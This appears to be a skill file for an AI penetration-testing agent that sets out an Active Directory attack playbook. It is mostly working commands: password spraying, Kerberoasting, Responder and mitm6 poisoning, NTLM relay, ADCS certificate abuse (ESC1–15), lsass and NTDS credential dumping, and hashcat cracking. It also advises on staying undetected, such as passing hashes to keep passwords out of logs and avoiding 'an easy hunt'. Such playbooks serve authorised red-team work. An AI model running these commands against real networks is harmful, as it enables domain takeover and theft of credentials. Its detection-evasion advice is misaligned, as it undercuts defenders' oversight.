---
name: ad-attack
description: Invoke when the scope contains a domain, SMB/LDAP/Kerberos ports, or Windows hosts.
---

# Active Directory / Windows

## Order

1. **Resolve the DC, without noise.** DNS SRV `_ldap._tcp.dc._msdcs.<domain>` via the
   target resolver; note every DC and the domain functional level.
2. **Null session first.** `nxc smb <dc> -u '' -p '' --shares`,
   `enum4linux-ng -A <dc>`. Only then anonymous LDAP:
   `ldapsearch -x -H ldap://<dc> -s base namingcontexts`.
3. **Username harvest** before spraying: `nxc smb <dc> --users`, Kerberos pre-auth
   (`impacket-GetNPUsers -dc-ip <dc> -usersfile users.txt <domain>/`), website metadata,
   `grep -rioE '[a-z]+\\.[a-z]+@<domain>'` over anything already collected.
4. **Password policy, then spray.** Read `minPwdLength`/lockout via
   `nxc smb <dc> --pass-pol`. Spray at most `users × (policy − 1)`; one password
   per round, `--continue-on-success`, wait for the lockout window between rounds.
5. **Authenticated enumeration.** `nxc smb <dc> --shares --sessions
   --loggedon-users --groups --local-groups`, then the collector in *BloodHound*
   below.
6. **Attack the shortest path**: Kerberoast → cracked service account → local admin
   reuse → delegation → ACL. Check `SeImpersonate`/`SeAssignPrimaryToken` on shells
   you already hold before starting a new path.

## Credential care

- Prefer **`-H <NT hash>`** over cracking when you have it; pass-the-hash leaves no
  password in logs.
- Keep one account per activity. A service account seen from three hosts at once is
  an easy hunt.
- `nxc smb <target> -u <user> -H <hash> -x 'hostname && whoami /groups'` —
  always confirm the privileges you think you have before exploiting.

## Traps

- DC-only checks miss member servers; member reconnects hit the DC.
- `--shares` against many hosts in parallel is loud. Serialize with `stealth`.
- A successful spray without a policy read is luck; check lockout first.

## Poisoning — responder, mitm6

Both are in the image (`responder` is a wrapper around the lgandx source tree).
`pip install responder` is a trap: PyPI `Responder` is a web framework, not the
poisoner — a rebuild must clone `lgandx/Responder`.

Poisoning only pays on a flat segment where SMB signing is off (or for NTLMv2
cracking when it is not). Run them on the engagement interface, never the WAN one.

```sh
responder -I <iface> -A                 # passive first: who talks LLMNR/NBT-NS
responder -I <iface> -wv                # WPAD + verbose; -P forces NTLM auth
mitm6 -d <domain> -i <iface> --ignore-nofqdn
```

- **Do not run Responder's SMB/HTTP listeners while relaying.** Set `SMB = Off` and
  `HTTP = Off` in `Responder.conf` so `impacket-ntlmrelayx` owns 445/80.
- `mitm6` is the quieter lever: Windows prefers IPv6 DNS/DHCPv6, both unauthenticated.
  Pair it with `impacket-ntlmrelayx` LDAP(S); the machine account it triggers is what the
  relay turns into an RBCD/ACL write that survives a reboot.
- Loot the WPAD proxy config that Responder prints; it is a second, independent
  interception path.

## Relay targets

Build the target list from hosts that answer **signing=false**, not from a /24 guess:

```sh
nxc smb <cidr> -u '' -p '' --gen-relay-list relay.txt
impacket-ntlmrelayx -tf relay.txt -smb2support -socks          # hold sessions, drive them later
impacket-ntlmrelayx -t ldaps://<dc> --escalate-user <user> --remove-target
impacket-ntlmrelayx -t smb://<host> -smb2support -l loot/relay
impacket-ntlmrelayx -t mssql://<host> -smb2support -q 'select suser_sname()'
impacket-ntlmrelayx -t http://<ca>/certsrv/certfnsh.asp -smb2support --adcs --template <tpl>
```

| Target | Needs | Gets |
|---|---|---|
| `smb://host` | signing off | SAM/LSA dump, `-socks` session for `impacket-secretsdump` |
| `ldaps://dc` | LDAP signing + channel binding off | RBCD, ACL write, `--escalate-user` |
| `http://ca/certsrv` | ESC8, Web Enrollment | a machine/user certificate, then a TGT |
| `mssql://host` | mixed auth | SQL `sysadmin` query and `-q` execution |

Triggers when no authenticating user is around:
`nxc smb <host> -u <u> -p <p> -M coerce_plus -o LISTENER=<attacker-ip>`
(module list is authoritative: `nxc smb -L`). `--remove-target` stops one victim
from being relayed twice; `-socks` keeps captured sessions in the relay's SOCKS
proxy (127.0.0.1:1080 by default) so they can be driven before the hash is cracked.

## ADCS — ESC paths

Enumerate first, with an authenticated account:
`certipy find -u <user>@<domain> -p <pass> -dc-ip <dc> -vulnerable -stdout`.
Read the ESC class before acting; request with `certipy req` and turn the `.pfx`
into a TGT/NT hash with `certipy auth -pfx <f>.pfx -dc-ip <dc>`.

| ESC | Condition | Action |
|---|---|---|
| 1 | template allows SAN + client auth | `req -ca <ca> -template <tpl> -upn administrator@<domain>` |
| 2 | Any Purpose / no EKU | as ESC1, or `-upn` a DA |
| 3 | enrollment agent template | `req -template <agent>` then `req -template <user> -on-behalf-of '<dom>\<u>' -pfx agent.pfx` |
| 4 | writable template | `certipy template -template <tpl> -save-configuration tpl.json`, flip to ESC1, write `tpl.json` back with `-write-configuration` |
| 6 | `EDITF_ATTRIBUTESUBJECTALTNAME2` on the CA | any client-auth template + `-upn` |
| 7 | Manage CA / Manage Certificates | `certipy ca -ca <ca> -add-officer <u>`, `-enable-template SubCA`, `req -retrieve <id>` |
| 8 | Web Enrollment + relay | `impacket-ntlmrelayx --adcs` (above); no template write needed |
| 9/10 | no security extension / weak mapping | change the controlled account's UPN with `certipy account update -upn`, request, revert |
| 13 | issuance policy linked to a group | request the template; the cert carries the group SID |
| 15 | schema-v1 template with Application Policies | `req -template <tpl> -upn <target>` |

ESC5 (PKI object ACL) and ESC11 (ICPR RPC relay) have no single certipy call:
check them with `certipy find -vulnerable` output and RelayRPC (external) for 11.

## NetExec modules

`nxc <proto> -L` is the authoritative list; run one module per call with creds, e.g.
`nxc smb <t> -u <u> -p <p> -M lsassy`. What is worth reaching for:

| Goal | Module |
|---|---|
| lsass parse (remote) | `lsassy`, `nanodump`, `handlekatz`, `procdump` |
| registry secrets | `wdigest`, `reg-winlogon`, `gpp_autologin`, `gpp_password` |
| host posture | `enum_av`, `enum_cve`, `enum_ca`, `spooler`, `webdav` |
| ADCS / coercion | `enum_ca`, `coerce_plus`, `dfscoerce`, `petitpotam` |
| DC takeover | `zerologon`, `nopac`, `ntdsutil`, `backup_operator`, `printnightmare` |
| app loot | `winscp`, `putty`, `mobaxterm`, `mremoteng`, `keepass_trigger`, `veeam`, `vnc` |
| shares | `spider_plus`, `drop-sc`, `drop-library-ms` |

Modules marked `[REMOVED]` in `-L` were folded into `enum_cve`/`coerce_plus`; do
not cite the removed name as a working module.

## BloodHound

Collect with the domain account, zip it, import into **BloodHound CE**.

```sh
bloodhound-ce-python -u <u> -p <p> -d <domain> -ns <dc> -c All --zip
bloodhound-python   -u <u> -p <p> -d <domain> -ns <dc> -c DCOnly --zip   # quiet pass
```

- `DCOnly` is one LDAP connection to the DC; `All` adds sessions, local admins and
  RDP — louder, and only worth it once you hold an account.
- **Neo4j is external.** The image ships the collectors only. Import through the CE
  UI (`:8080`) or its upload API; the graph database runs in the CE compose stack.
- Read the shortest path to Domain Admins, Kerberoastable users, unconstrained
  delegation, and ADCS edges before choosing an exploit. Re-collect after each
  privilege change — stale graphs send you down dead ends.

## Hashes to hashcat

`impacket-secretsdump -hashes :<nt> '<dom>/<u>'@<host> -just-dc-ntlm -outputfile loot/<host>/ntds`
writes `ntds.ntds` / `ntds.ntds.ntlm`. Identify, then crack with the ruleset:

```sh
hashcat --identify loot/<host>/ntds.ntlm
hashcat -m 1000 loot/<host>/ntds.ntlm /usr/share/seclists/Discovery/Web-Content/raft-small-words.txt \
  -r /usr/share/hashcat/rules/best64.rule
```

| Material | Mode |
|---|---|
| NT hash | `1000` |
| NetNTLMv2 (Responder, relay capture) | `5600` |
| Kerberoast TGS (etype 23) | `13100` |
| AS-REP (etype 23) | `18200` |
| DCC2 / MS-Cache v2 | `2100` |

A `.pfx` needs no crack: `certipy auth -pfx` yields the NT hash directly.
`john` is the fallback when hashcat has no backend on the host.

## Smoke path

```sh
nxc smb <dc> -u '' -p '' --shares --pass-pol
certipy find -u <user>@<domain> -p <pass> -dc-ip <dc> -vulnerable
hashcat --identify loot/<host>/ntds.ntlm
```
